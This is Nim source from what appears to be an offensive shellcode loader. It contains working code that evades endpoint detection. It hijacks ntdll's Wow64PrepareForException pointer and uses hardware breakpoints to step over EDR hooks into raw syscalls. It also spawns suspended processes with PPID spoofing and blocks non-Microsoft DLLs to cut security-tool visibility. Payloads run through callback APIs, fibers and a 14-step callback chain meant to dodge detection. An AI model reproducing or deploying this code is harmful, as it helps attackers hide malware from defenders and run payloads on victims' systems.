      type NtSetInformationWorkerFactoryProc = proc(WorkerFactoryHandle: HANDLE, WorkerFactoryInformationClass: ULONG, WorkerFactoryInformation: PVOID, WorkerFactoryInformationLength: ULONG): NTSTATUS {.stdcall.}
      let pNtSetInformationWorkerFactory = cast[NtSetInformationWorkerFactoryProc](GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtSetInformationWorkerFactory"))
      if pNtSetInformationWorkerFactory == nil:
        return 0xC0000001'i32
      return pNtSetInformationWorkerFactory(WorkerFactoryHandle, cast[ULONG](WorkerFactoryInformationClass), WorkerFactoryInformation, WorkerFactoryInformationLength)



#═══════════════════════════════════════════════════════════════
# EXCEPTION DISPATCHER BYPASS (KiUserExceptionDispatcher Step-Over)
#═══════════════════════════════════════════════════════════════

when USE_EXCEPTION_DISPATCHER:
  # Exception handling structures for early interception
  type
    M128A {.pure.} = object
      Low: uint64
      High: int64

    EXCEPTION_RECORD {.pure.} = object
      ExceptionCode: DWORD
      ExceptionFlags: DWORD
      ExceptionRecord: ptr EXCEPTION_RECORD
      ExceptionAddress: PVOID
      NumberParameters: DWORD
      ExceptionInformation: array[15, ULONG_PTR]

    CONTEXT_AMD64 {.pure.} = object
      P1Home: uint64
      P2Home: uint64
      P3Home: uint64
      P4Home: uint64
      P5Home: uint64
      P6Home: uint64
      ContextFlags: DWORD
      MxCsr: DWORD
      SegCs: WORD
      SegDs: WORD
      SegEs: WORD
      SegFs: WORD
      SegGs: WORD
      SegSs: WORD
      EFlags: DWORD
      Dr0: uint64
      Dr1: uint64
      Dr2: uint64
      Dr3: uint64
      Dr6: uint64
      Dr7: uint64
      Rax: uint64
      Rcx: uint64
      Rdx: uint64
      Rbx: uint64
      Rsp: uint64
      Rbp: uint64
      Rsi: uint64
      Rdi: uint64
      R8: uint64
      R9: uint64
      R10: uint64
      R11: uint64
      R12: uint64
      R13: uint64
      R14: uint64
      R15: uint64
      Rip: uint64
      FltSave: array[512, byte]
      VectorRegister: array[26, M128A]
      VectorControl: uint64
      DebugControl: uint64
      LastBranchToRip: uint64
      LastBranchFromRip: uint64
      LastExceptionToRip: uint64
      LastExceptionFromRip: uint64

    ANSI_STRING {.pure.} = object
      Length: uint16
      MaximumLength: uint16
      Buffer: ptr char

  # Constants
  const
    STATUS_SINGLE_STEP = 0x80000004'i32
    CONTEXT_DEBUG_REGISTERS = 0x00000010'i32

  # Global state for exception dispatcher
  var
    wow64PrepareForExceptionPtr: pointer = nil
    exceptionDispatcherHooked: bool = false

  # Forward declarations for syscalls
  proc NtContinue(ContextRecord: ptr CONTEXT_AMD64, TestAlert: BOOLEAN): NTSTATUS {.stdcall, dynlib: "ntdll", importc.}
  proc RtlCaptureContext(ContextRecord: ptr CONTEXT_AMD64) {.stdcall, dynlib: "ntdll", importc.}

  proc findWow64PrepareForException(moduleBase: pointer): pointer =
    ## Finds the Wow64PrepareForException function pointer in ntdll's .rdata section
    ## This pointer is called by KiUserExceptionDispatcher before VEH/SEH handlers
    when defined(VERBOSE):
      echo "[*] Searching for Wow64PrepareForException pointer in ntdll"

    if moduleBase == nil:
      return nil

    # Parse PE headers
    let dosHeader = cast[ptr IMAGE_DOS_HEADER](moduleBase)
    if dosHeader.e_magic != 0x5A4D:  # "MZ"
      when defined(VERBOSE):
        echo "[!] Invalid DOS header"
      return nil

    let ntHeaders = cast[ptr IMAGE_NT_HEADERS](cast[int](moduleBase) + dosHeader.e_lfanew)
    if ntHeaders.Signature != 0x00004550:  # "PE\0\0"
      when defined(VERBOSE):
        echo "[!] Invalid PE signature"
      return nil

    # Find .rdata section (read-only data where Wow64PrepareForException lives)
    let firstSection = cast[ptr IMAGE_SECTION_HEADER](cast[int](ntHeaders) + sizeof(IMAGE_NT_HEADERS))
    var rdataSection: ptr IMAGE_SECTION_HEADER = nil

    for i in 0..<int(ntHeaders.FileHeader.NumberOfSections):
      let section = cast[ptr IMAGE_SECTION_HEADER](cast[int](firstSection) + i * sizeof(IMAGE_SECTION_HEADER))
      var sectionName = ""
      for j in 0..<8:
        if section.Name[j] != 0:
          sectionName.add(char(section.Name[j]))

      if sectionName == ".rdata":
        rdataSection = section
        when defined(VERBOSE):
          echo &"[+] Found .rdata section at RVA: {section.VirtualAddress:#x}, size: {section.Misc.VirtualSize}"
        break

    if rdataSection == nil:
      when defined(VERBOSE):
        echo "[!] .rdata section not found"
      return nil

    # Search for "Wow64PrepareForException" ANSI_STRING and its function pointer
    let rdataStart = cast[pointer](cast[int](moduleBase) + rdataSection.VirtualAddress)
    let rdataEnd = cast[int](rdataStart) + int(rdataSection.Misc.VirtualSize)

    var currentPos = cast[int](rdataStart)
    let targetName = "Wow64PrepareForException"
    let targetLength = uint16(targetName.len)

    while currentPos < rdataEnd - 100:  # Leave room for structure
      let potentialAnsiString = cast[ptr ANSI_STRING](currentPos)

      # Check if this looks like an ANSI_STRING for our target
      if potentialAnsiString.Length == targetLength and
         potentialAnsiString.MaximumLength == targetLength + 1 and
         potentialAnsiString.Buffer != nil:

        # Verify the buffer points to valid memory in .rdata
        let bufferAddr = cast[int](potentialAnsiString.Buffer)
        if bufferAddr >= cast[int](moduleBase) and bufferAddr < rdataEnd:
          # Compare the string
          var matches = true
          for i in 0..<int(targetLength):
            let charPtr = cast[ptr char](cast[int](potentialAnsiString.Buffer) + i)
            if charPtr[] != targetName[i]:
              matches = false
              break

          if matches:
            # Found the ANSI_STRING! The function pointer should be next (8 bytes after)
            let functionPtrAddr = cast[ptr pointer](currentPos + sizeof(ANSI_STRING))
            when defined(VERBOSE):
              echo &"[+] Found Wow64PrepareForException ANSI_STRING at: {currentPos:#x}"
              echo &"[+] Function pointer location: {cast[int](functionPtrAddr):#x}"
              echo &"[+] Current function pointer value: {cast[int](functionPtrAddr[]):#x}"
            return functionPtrAddr

      currentPos += 8  # Advance by pointer size

    when defined(VERBOSE):
      echo "[!] Wow64PrepareForException pointer not found"
    return nil

  proc exceptionHandler(exceptionRecord: ptr EXCEPTION_RECORD, contextRecord: ptr CONTEXT_AMD64): pointer {.stdcall.} =
    ## Early exception handler that intercepts before VEH/SEH
    ## Modifies context to step over EDR hooks and execute raw syscalls
    when defined(VERBOSE):
      echo &"[*] Exception handler called: Code=0x{exceptionRecord.ExceptionCode:08x}, RIP=0x{contextRecord.Rip:016x}, Dr0=0x{contextRecord.Dr0:016x}"

    # Check if this is a single-step exception from our hardware breakpoint
    if exceptionRecord.ExceptionCode == STATUS_SINGLE_STEP:
      # Verify RIP is at our breakpoint (Dr0)
      if contextRecord.Rip == contextRecord.Dr0:
        when defined(VERBOSE):
          echo &"[*] Hardware breakpoint hit at 0x{contextRecord.Rip:016x}"

        # Find the syscall number and syscall instruction address
        let funcAddr = contextRecord.Rip - 3  # Breakpoint is at +3, go back to function start

        # Look up SSN from syscallTable using the function address
        var foundSSN: DWORD = 0
        var foundSyscallAddr: uint64 = 0

        for name, info in syscallTable.pairs():
          # Check if this function address matches (within reasonable range)
          let infoAddr = cast[uint64](info.address)
          if funcAddr >= cast[uint64](GetProcAddress(GetModuleHandleA("ntdll.dll"), name)) and
             funcAddr < cast[uint64](GetProcAddress(GetModuleHandleA("ntdll.dll"), name)) + 50:
            foundSSN = info.ssn
            foundSyscallAddr = infoAddr
            when defined(VERBOSE):
              echo &"[+] Matched function: {name}, SSN: 0x{foundSSN:02x}"
            break

        if foundSSN != 0 and foundSyscallAddr != 0:
          # Clear the hardware breakpoint
          contextRecord.Dr0 = 0
          contextRecord.Dr7 = 0

          # Set RAX to SSN (syscall number)
          contextRecord.Rax = uint64(foundSSN)

          # Set RIP to syscall instruction (0x0F 0x05)
          contextRecord.Rip = foundSyscallAddr

          when defined(VERBOSE):
            echo &"[+] Context modified: RAX=0x{contextRecord.Rax:02x}, RIP=0x{contextRecord.Rip:016x}"

          # Resume execution with modified context (bypass the hook!)
          discard NtContinue(contextRecord, 0)

    return nil  # Let other handlers process if we didn't handle it

  proc hookExceptionDispatcher(): bool =
    ## Hooks Wow64PrepareForException to intercept exceptions before VEH/SEH
    if exceptionDispatcherHooked:
      return true

    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0:
      when defined(VERBOSE):
        echo "[!] Failed to get ntdll handle"
      return false

    # Find the Wow64PrepareForException function pointer
    wow64PrepareForExceptionPtr = findWow64PrepareForException(cast[pointer](ntdll))
    if wow64PrepareForExceptionPtr == nil:
      when defined(VERBOSE):
        echo "[!] Failed to find Wow64PrepareForException pointer"
      return false

    when defined(VERBOSE):
      echo &"[+] Wow64PrepareForException pointer at: {cast[int](wow64PrepareForExceptionPtr):#x}"

    # Change memory protection to read-write
    var oldProtect: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), PAGE_READWRITE, addr oldProtect) == 0:
      when defined(VERBOSE):
        echo "[!] Failed to change memory protection"
      return false

    # Write our exception handler address to the pointer
    cast[ptr pointer](wow64PrepareForExceptionPtr)[] = cast[pointer](exceptionHandler)

    # Restore original protection
    var dummy: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), oldProtect, addr dummy) == 0:
      when defined(VERBOSE):
        echo "[!] Failed to restore memory protection"
      return false

    exceptionDispatcherHooked = true
    when defined(VERBOSE):
      echo "[+] Exception dispatcher hooked successfully"

    return true

  proc unhookExceptionDispatcher(): bool =
    ## Restores the original Wow64PrepareForException pointer
    if not exceptionDispatcherHooked or wow64PrepareForExceptionPtr == nil:
      return true

    var oldProtect: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), PAGE_READWRITE, addr oldProtect) == 0:
      return false

    # Clear the pointer (set to NULL)
    cast[ptr pointer](wow64PrepareForExceptionPtr)[] = nil

    var dummy: DWORD = 0
    if VirtualProtect(wow64PrepareForExceptionPtr, sizeof(pointer), oldProtect, addr dummy) == 0:
      return false

    exceptionDispatcherHooked = false
    when defined(VERBOSE):
      echo "[+] Exception dispatcher unhooked"

    return true

  proc setHardwareBreakpoint(address: uint64): bool =
    ## Sets a hardware breakpoint at the specified address using debug registers
    when defined(VERBOSE):
      echo &"[*] Setting hardware breakpoint at: 0x{address:016x}"

    # Capture current thread context
    var context: CONTEXT_AMD64
    zeroMem(addr context, sizeof(context))
    context.ContextFlags = CONTEXT_DEBUG_REGISTERS

    RtlCaptureContext(addr context)

    # Set Dr0 to the breakpoint address (hooked function at +3 offset)
    context.Dr0 = address

    # Set Dr7 to enable Dr0 breakpoint (bit 0 = 1)
    context.Dr7 = 0x00000001'u64

    when defined(VERBOSE):
      echo &"[+] Hardware breakpoint configured: Dr0=0x{context.Dr0:016x}, Dr7=0x{context.Dr7:016x}"

    # Apply the context (this will trigger the breakpoint on next access)
    let status = NtContinue(addr context, 0)
    if status != 0:
      when defined(VERBOSE):
        echo &"[!] NtContinue failed: 0x{status:08x}"
      return false

    return true

  proc enableExceptionDispatcherForSyscall(syscallName: string): bool =
    ## Enables exception-based bypass for a specific syscall
    ## Sets hardware breakpoint at the hooked location (+3 offset where inline hooks are)
    if not syscallTable.hasKey(syscallName):
      when defined(VERBOSE):
        echo &"[!] Syscall {syscallName} not in table"
      return false

    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0:
      return false

    let funcAddr = cast[uint64](GetProcAddress(ntdll, syscallName))
    if funcAddr == 0:
      return false

    # Check if function is hooked at offset +3 (typical inline hook location)
    let hookAddr = funcAddr + 3
    let opcode = cast[ptr byte](hookAddr)[]

    if opcode != 0xE9:  # JMP instruction
      when defined(VERBOSE):
        echo &"[*] {syscallName} not hooked at +3 (opcode: 0x{opcode:02x})"
      return true  # Not hooked, no need for breakpoint

    when defined(VERBOSE):
      echo &"[+] Detected hook in {syscallName} at 0x{hookAddr:016x}"

    # Set hardware breakpoint at the hook location
    return setHardwareBreakpoint(hookAddr)



#═══════════════════════════════════════════════════════════════
# CALLBACK-BASED EXECUTION APIs
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_ENUM_MONITORS:
    # EnumDisplayMonitors callback signature
    type MONITORENUMPROC = proc(hMonitor: HANDLE, hdcMonitor: HDC, lprcMonitor: ptr RECT, dwData: LPARAM): WINBOOL {.stdcall.}

    # EnumDisplayMonitors API from user32.dll
    proc EnumDisplayMonitors(hdc: HDC, lprcClip: ptr RECT, lpfnEnum: MONITORENUMPROC, dwData: LPARAM): WINBOOL
      {.stdcall, dynlib: "user32", importc: "EnumDisplayMonitors".}

  when USE_ENUM_FONTS:
    # EnumFontFamilies callback signature
    type FONTENUMPROC = proc(lpelfe: pointer, lpntme: pointer, FontType: DWORD, lParam: LPARAM): int32 {.stdcall.}

    # EnumFontFamiliesA API from gdi32.dll
    proc EnumFontFamiliesA(hdc: HDC, lpszFamily: LPCSTR, lpEnumFontFamProc: FONTENUMPROC, lParam: LPARAM): int32
      {.stdcall, dynlib: "gdi32", importc: "EnumFontFamiliesA".}

    # Need GetDC to get device context
    proc GetDC(hWnd: HWND): HDC
      {.stdcall, dynlib: "user32", importc: "GetDC".}

    proc ReleaseDC(hWnd: HWND, hDC: HDC): int32
      {.stdcall, dynlib: "user32", importc: "ReleaseDC".}

  when USE_ENUM_LOCALES:
    # EnumSystemLocales callback signature
    type LOCALE_ENUMPROC = proc(lpLocaleString: LPSTR): WINBOOL {.stdcall.}

    # EnumSystemLocalesA API from kernel32.dll
    proc EnumSystemLocalesA(lpLocaleEnumProc: LOCALE_ENUMPROC, dwFlags: DWORD): WINBOOL
      {.stdcall, dynlib: "kernel32", importc: "EnumSystemLocalesA".}

  when USE_ENUM_CHILD_WINDOWS:
    # EnumChildWindows callback signature
    type WNDENUMPROC = proc(hwnd: HWND, lParam: LPARAM): WINBOOL {.stdcall.}

    # EnumChildWindows API from user32.dll
    proc EnumChildWindows(hWndParent: HWND, lpEnumFunc: WNDENUMPROC, lParam: LPARAM): WINBOOL
      {.stdcall, dynlib: "user32", importc: "EnumChildWindows".}

    # GetDesktopWindow - returns handle to desktop (always has children)
    proc GetDesktopWindow(): HWND
      {.stdcall, dynlib: "user32", importc: "GetDesktopWindow".}

  when USE_ENUM_UI_LANGUAGES:
    # EnumUILanguagesW callback signature
    type UILANGUAGE_ENUMPROCW = proc(lpUILanguageString: LPWSTR, lParam: LONG_PTR): WINBOOL {.stdcall.}

    # EnumUILanguagesW API from kernel32.dll
    proc EnumUILanguagesW(lpUILanguageEnumProc: UILANGUAGE_ENUMPROCW, dwFlags: DWORD, lParam: LONG_PTR): WINBOOL
      {.stdcall, dynlib: "kernel32", importc: "EnumUILanguagesW".}

  when USE_TIMER_CALLBACK:
    # Timer callback signature (same as used by thread pool timer callbacks)
    type WAITORTIMERCALLBACK = proc(lpParameter: LPVOID, TimerOrWaitFired: WINBOOL) {.stdcall.}

    # CreateTimerQueueTimer - creates a timer-queue timer; callback fires without CreateThread
    proc CreateTimerQueueTimer(phNewTimer: ptr HANDLE, TimerQueue: HANDLE,
      Callback: WAITORTIMERCALLBACK, Parameter: LPVOID,
      DueTime: DWORD, Period: DWORD, Flags: ULONG): WINBOOL
      {.stdcall, dynlib: "kernel32", importc: "CreateTimerQueueTimer".}

  # when USE_SELF_DELETE: no declarations needed — FILE_RENAME_INFO, FILE_DISPOSITION_INFO,
  # SetFileInformationByHandle, and GetModuleFileNameW are all provided by winim/lean

#═══════════════════════════════════════════════════════════════
# FIBERS EXECUTION APIs (for --fibers)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_FIBERS:
    # Fiber callback signature
    type LPFIBER_START_ROUTINE = proc(lpFiberParameter: LPVOID) {.stdcall.}

    # ConvertThreadToFiber - Converts the current thread into a fiber
    proc ConvertThreadToFiber(lpParameter: LPVOID): LPVOID
      {.stdcall, dynlib: "kernel32", importc: "ConvertThreadToFiber".}

    # CreateFiber - Creates a new fiber
    proc CreateFiber(dwStackSize: SIZE_T, lpStartAddress: LPFIBER_START_ROUTINE, lpParameter: LPVOID): LPVOID
      {.stdcall, dynlib: "kernel32", importc: "CreateFiber".}

    # SwitchToFiber - Schedules a fiber for execution
    proc SwitchToFiber(lpFiber: LPVOID) {.stdcall, dynlib: "kernel32", importc: "SwitchToFiber".}

    # DeleteFiber - Deletes an existing fiber
    proc DeleteFiber(lpFiber: LPVOID) {.stdcall, dynlib: "kernel32", importc: "DeleteFiber".}



##[
  Process Spawn with Extended Attributes

  Helper for spawning processes with STARTUPINFOEXA attributes:
  - PPID Spoofing (PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)
  - Block Non-Microsoft DLLs (PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY)

  Used by: WTH, Process Hollowing, Worker Factory, Caro-Kann remote

  IMPORTANT - Block Non-Microsoft DLLs Limitation:
  ===============================================
  BNDM blocks ALL non-Microsoft signed DLLs, including:
  - EDR hook DLLs (intended - blocks AV/EDR visibility)
  - OpenSSL / crypto libraries (side effect - breaks HTTPS C2 agents)
  - Any third-party DLLs your shellcode depends on

  If your payload requires non-MS DLLs (e.g., C2 agents with OpenSSL):
  - Use PPID spoofing WITHOUT --block-non-ms-dlls
  - OR modify payload to use Windows native APIs (WinHTTP, Schannel)
  - OR statically link dependencies into shellcode

  BNDM is best for:
  - Pure in-memory payloads with no external dependencies
  - Testing EDR hook prevention
  - Demonstrating mitigation policy effectiveness
]##

when defined(LOADER):
  import winim/lean
  import std/strformat
  # Define flags for PPID spoofing and Block Non-MS DLLs
  const
    USE_PPID_SPOOF = PPID_PARENT_NAME != ""         # Enabled when --ppid-spoof is used
    USE_BLOCK_NON_MS = defined(blockNonMs)          # Block non-Microsoft DLLs in spawned process

  when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
    # Windows API constants not in winim/lean
    const
      PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000'u
      PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY = 0x00020007'u
      PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON = 1'u64 shl 44

    # Toolhelp32 constants/types/procs may already be declared by
    # syscalls/definitions.nim when --inject-process or --rwx-hunt is used.
    # Guard with `when not declared()` so both paths can coexist.
    when not declared(TH32CS_SNAPPROCESS):
      const TH32CS_SNAPPROCESS = 0x00000002'u32
    when not declared(MAX_PATH):
      const MAX_PATH = 260

    when not declared(PROCESSENTRY32):
      type
        PROCESSENTRY32* {.pure.} = object
          dwSize*: DWORD
          cntUsage*: DWORD
          th32ProcessID*: DWORD
          th32DefaultHeapID*: ULONG_PTR
          th32ModuleID*: DWORD
          cntThreads*: DWORD
          th32ParentProcessID*: DWORD
          pcPriClassBase*: LONG
          dwFlags*: DWORD
          szExeFile*: array[MAX_PATH, char]

    when not declared(CreateToolhelp32Snapshot):
      proc CreateToolhelp32Snapshot*(dwFlags: DWORD, th32ProcessID: DWORD): HANDLE {.stdcall, dynlib: "kernel32", importc: "CreateToolhelp32Snapshot".}
    when not declared(Process32First):
      proc Process32First*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): BOOL {.stdcall, dynlib: "kernel32", importc: "Process32First".}
    when not declared(Process32Next):
      proc Process32Next*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): BOOL {.stdcall, dynlib: "kernel32", importc: "Process32Next".}

    proc spawnSuspended(cmdLinePath: string, extraFlags: DWORD = 0): PROCESS_INFORMATION =
      ## Spawn process with PPID spoofing and/or BNDM
      ## Returns PROCESS_INFORMATION with hProcess = 0 on failure

      # Count how many attributes we need
      let attrCount = (if USE_PPID_SPOOF: 1 else: 0) + (if USE_BLOCK_NON_MS: 1 else: 0)

      # Get required size for attribute list
      var size: SIZE_T = 0
      discard InitializeProcThreadAttributeList(nil, cast[DWORD](attrCount), 0, addr size)

      # Allocate buffer for attribute list
      let attrListBuf = alloc(size)
      let attrList = cast[LPPROC_THREAD_ATTRIBUTE_LIST](attrListBuf)

      # Initialize attribute list
      if InitializeProcThreadAttributeList(attrList, cast[DWORD](attrCount), 0, addr size) == 0:
        when defined(VERBOSE): echo "[!] InitializeProcThreadAttributeList failed"
        dealloc(attrListBuf)
        result.hProcess = 0
        return

      var hParent: HANDLE = 0

      # Add PPID spoofing attribute
      when USE_PPID_SPOOF:
        # Find parent process by name
        let hSnapshot = CreateToolhelp32Snapshot(cast[DWORD](TH32CS_SNAPPROCESS), cast[DWORD](0))
        if hSnapshot != INVALID_HANDLE_VALUE:
          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let exeName = cast[cstring](addr pe32.szExeFile[0])
              if $exeName == PPID_PARENT_NAME:
                hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe32.th32ProcessID)
                if hParent != 0:
                  discard UpdateProcThreadAttribute(
                    attrList, cast[DWORD](0),
                    cast[DWORD_PTR](PROC_THREAD_ATTRIBUTE_PARENT_PROCESS),
                    addr hParent, sizeof(HANDLE).SIZE_T,
                    nil, nil
                  )
                  when defined(VERBOSE): echo &"[+] PPID spoofing: parent = {PPID_PARENT_NAME} (PID {pe32.th32ProcessID})"
                break

              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

      # Add Block Non-Microsoft DLLs attribute
      when USE_BLOCK_NON_MS:
        var mitigationPolicy: uint64 = PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
        discard UpdateProcThreadAttribute(
          attrList, cast[DWORD](0),
          cast[DWORD_PTR](PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY),
          addr mitigationPolicy, sizeof(uint64).SIZE_T,
          nil, nil
        )
        when defined(VERBOSE): echo "[+] Block non-MS DLLs: enabled"

      # Setup STARTUPINFOEXA
      var si: STARTUPINFOEXA
      si.StartupInfo.cb = cast[DWORD](sizeof(STARTUPINFOEXA))
      si.lpAttributeList = attrList

      # Prepare command line (mutable)
      var cmdLine = newString(cmdLinePath.len + 1)
      cmdLine[0 ..< cmdLinePath.len] = cmdLinePath
      cmdLine[cmdLinePath.len] = '\0'

      # Create process with extended attributes
      var pi: PROCESS_INFORMATION
      let success = CreateProcessA(
        nil, cast[LPSTR](addr cmdLine[0]),
        nil, nil, FALSE,
        CREATE_SUSPENDED or EXTENDED_STARTUPINFO_PRESENT or extraFlags,
        nil, nil,
        cast[LPSTARTUPINFOA](addr si.StartupInfo), addr pi
      )

      # Cleanup
      DeleteProcThreadAttributeList(attrList)
      dealloc(attrListBuf)
      if hParent != 0:
        CloseHandle(hParent)

      if success == 0:
        when defined(VERBOSE): echo &"[!] CreateProcess failed: {GetLastError()}"
        result.hProcess = 0
      else:
        result = pi


# injection/callback_chain.nim
# Deep Callback Chaining - 14-level sequential callbacks for EDR evasion
# Chains multiple Windows API callbacks before executing payload
# No thread creation - pure callback-driven execution
#
# IAT Hashing: When --iat-hashing is enabled, all 14 callback APIs are
# resolved at runtime via hash lookup instead of static imports.

import winim/lean
import std/[atomics, strformat]

# Calculate per-callback delay from total delay
when defined(LOADER):
  when CALLBACK_CHAIN_DELAY > 0:
    const perCallbackDelay = CALLBACK_CHAIN_DELAY div 14  # Divide total delay by 14 callbacks

# Chain context structure
type
  ChainContext = object
    gateFlags: array[32, Atomic[int32]]  # Atomic flags for single-execution gates
    nextGate: int32                       # Current callback index (0-13)
    payloadAddr: pointer                  # Final payload address to execute
    payloadSize: int                      # Payload size (for debugging)

# Windows API callback type definitions (used for casting our handlers)
type
  CertEnumSystemStoreProc = proc(
    pvSystemStore: pointer,
    dwFlags: DWORD,
    pStoreInfo: pointer,
    pvReserved: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  CertEnumSystemStoreLocationProc = proc(
    pwszStoreLocation: LPCWSTR,
    dwFlags: DWORD,
    pvReserved: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  CryptEnumOIDInfoProc = proc(
    pInfo: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  ChildEnumProc = proc(
    hwnd: HWND,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  DesktopEnumProc = proc(
    lpszDesktop: LPWSTR,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  WindowEnumProc = proc(
    hwnd: HWND,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumLoadedModulesCallback = proc(
    ModuleName: PCSTR,
    ModuleBase: DWORD64,
    ModuleSize: ULONG,
    UserContext: pointer
  ): WINBOOL {.stdcall.}

  FontEnumProc = proc(
    lpelfe: pointer,
    lpntme: pointer,
    FontType: DWORD,
    lParam: LPARAM
  ): int32 {.stdcall.}

  LangGroupLocaleEnumProc = proc(
    LanguageGroup: DWORD,
    Locale: DWORD,
    lpLocaleString: LPWSTR,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

  GdiEnumProc = proc(
    lpLogObject: pointer,
    lParam: LPARAM
  ): int32 {.stdcall.}

  PwrSchemesEnumProc = proc(
    uiIndex: UINT,
    dwName: DWORD,
    sName: LPWSTR,
    dwDesc: DWORD,
    sDesc: LPWSTR,
    pp: pointer,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumResTypeProc = proc(
    hModule: HMODULE,
    lpType: LPWSTR,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

# Function pointer types for the enum functions themselves
type
  CertEnumSystemStoreType = proc(
    dwFlags: DWORD,
    pvSystemStoreLocationPara: pointer,
    pvArg: pointer,
    pfnEnum: CertEnumSystemStoreProc
  ): WINBOOL {.stdcall.}

  CertEnumSystemStoreLocationType = proc(
    dwFlags: DWORD,
    pvArg: pointer,
    pfnEnum: CertEnumSystemStoreLocationProc
  ): WINBOOL {.stdcall.}

  CryptEnumOIDInfoType = proc(
    dwGroupId: DWORD,
    dwFlags: DWORD,
    pvArg: pointer,
    pfnEnumOIDInfo: CryptEnumOIDInfoProc
  ): WINBOOL {.stdcall.}

  EnumChildWindowsType = proc(
    hWndParent: HWND,
    lpEnumFunc: ChildEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumDesktopsWType = proc(
    hwinsta: HWINSTA,
    lpEnumFunc: DesktopEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  GetProcessWindowStationType = proc(): HWINSTA {.stdcall.}

  EnumDesktopWindowsType = proc(
    hDesktop: HDESK,
    lpfn: WindowEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumDisplayMonitorsType = proc(
    hdc: HDC,
    lprcClip: ptr RECT,
    lpfnEnum: MONITORENUMPROC,
    dwData: LPARAM
  ): WINBOOL {.stdcall.}

  EnumerateLoadedModules64Type = proc(
    hProcess: HANDLE,
    EnumLoadedModulesCallback: EnumLoadedModulesCallback,
    UserContext: pointer
  ): WINBOOL {.stdcall.}

  EnumFontFamiliesExWType = proc(
    hdc: HDC,
    lpLogfont: ptr LOGFONTW,
    lpProc: FONTENUMPROCW,
    lParam: LPARAM,
    dwFlags: DWORD
  ): int32 {.stdcall.}

  EnumFontsWType = proc(
    hdc: HDC,
    lpFaceName: LPCWSTR,
    lpFontFunc: FontEnumProc,
    lParam: LPARAM
  ): int32 {.stdcall.}

  EnumLanguageGroupLocalesWType = proc(
    lpLangGroupLocaleEnumProc: LangGroupLocaleEnumProc,
    LanguageGroup: DWORD,
    dwFlags: DWORD,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

  EnumObjectsType = proc(
    hdc: HDC,
    nType: int32,
    lpFunc: GdiEnumProc,
    lParam: LPARAM
  ): int32 {.stdcall.}

  EnumPwrSchemesType = proc(
    lpfn: PwrSchemesEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumResourceTypesExWType = proc(
    hModule: HMODULE,
    lpEnumFunc: EnumResTypeProc,
    lParam: LONG_PTR,
    dwFlags: DWORD,
    LangId: LANGID
  ): WINBOOL {.stdcall.}

  GetDCType = proc(hWnd: HWND): HDC {.stdcall.}
  ReleaseDCType = proc(hWnd: HWND, hDC: HDC): int32 {.stdcall.}

# Global function pointers - resolved at runtime
var
  pCertEnumSystemStore: CertEnumSystemStoreType
  pCertEnumSystemStoreLocation: CertEnumSystemStoreLocationType
  pCryptEnumOIDInfo: CryptEnumOIDInfoType
  pEnumChildWindows: EnumChildWindowsType
  pEnumDesktopsW: EnumDesktopsWType
  pGetProcessWindowStation: GetProcessWindowStationType
  pEnumDesktopWindows: EnumDesktopWindowsType
  pEnumDisplayMonitors: EnumDisplayMonitorsType
  pEnumerateLoadedModules64: EnumerateLoadedModules64Type
  pEnumFontFamiliesExW: EnumFontFamiliesExWType
  pEnumFontsW: EnumFontsWType
  pEnumLanguageGroupLocalesW: EnumLanguageGroupLocalesWType
  pEnumObjects: EnumObjectsType
  pEnumPwrSchemes: EnumPwrSchemesType
  pEnumResourceTypesExW: EnumResourceTypesExWType
  pGetDC: GetDCType
  pReleaseDC: ReleaseDCType
  callbackApisResolved: bool = false

# Initialize callback chain APIs at runtime via GetProcAddress
# Note: These APIs use on-demand loading because their DLLs (crypt32, dbghelp, powrprof)
# aren't loaded at startup. This is fine - these are legitimate Windows enum functions
# that don't raise suspicion in IAT.
proc initCallbackChainApis() =
  if callbackApisResolved:
    return

  when defined(VERBOSE):
    echo "[*] Callback Chain: Resolving 17 APIs via GetProcAddress"

  let hCrypt32 = LoadLibraryA("crypt32.dll")
  let hUser32 = LoadLibraryA("user32.dll")
  let hGdi32 = LoadLibraryA("gdi32.dll")
  let hKernel32 = GetModuleHandleA("kernel32.dll")
  let hDbgHelp = LoadLibraryA("dbghelp.dll")
  let hPowrProf = LoadLibraryA("powrprof.dll")

  # Crypt32 APIs
